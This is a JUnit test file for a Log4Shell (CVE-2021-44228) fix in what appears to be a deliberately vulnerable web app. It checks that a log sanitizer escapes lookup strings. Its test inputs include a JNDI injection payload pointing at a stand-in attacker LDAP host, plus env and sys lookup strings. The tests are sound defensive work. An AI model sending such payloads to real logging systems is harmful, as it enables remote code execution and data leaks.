package dvl4wa;

import org.junit.jupiter.api.Test;
import static org.junit.jupiter.api.Assertions.*;

/** Unit tests for the header sanitization (CVE-2021-44228 fix #1). */
class SanitizeForLogTest {

  @Test
  void escapesJndiLookupSoItCannotTrigger() {
    String out = VulnServlet.sanitizeForLog("${jndi:ldap://attacker/x}");
    assertEquals("$\\{jndi:ldap://attacker/x}", out);
    assertFalse(out.contains("${"), "no unescaped lookup prefix must remain");
  }

  @Test
  void escapesEveryOccurrence() {
    String out = VulnServlet.sanitizeForLog("${env:A}-${sys:B}-${jndi:C}");
    assertFalse(out.contains("${"));
    assertEquals("$\\{env:A}-$\\{sys:B}-$\\{jndi:C}", out);
  }

  @Test
  void nullBecomesEmptyString() {
    assertEquals("", VulnServlet.sanitizeForLog(null));
  }

  @Test
  void plainTextIsUnchanged() {
    assertEquals("hello world 123", VulnServlet.sanitizeForLog("hello world 123"));
  }

  @Test
  void loneDollarOrBraceIsUnchanged() {
    assertEquals("cost is $5 {ok}", VulnServlet.sanitizeForLog("cost is $5 {ok}"));
  }
}
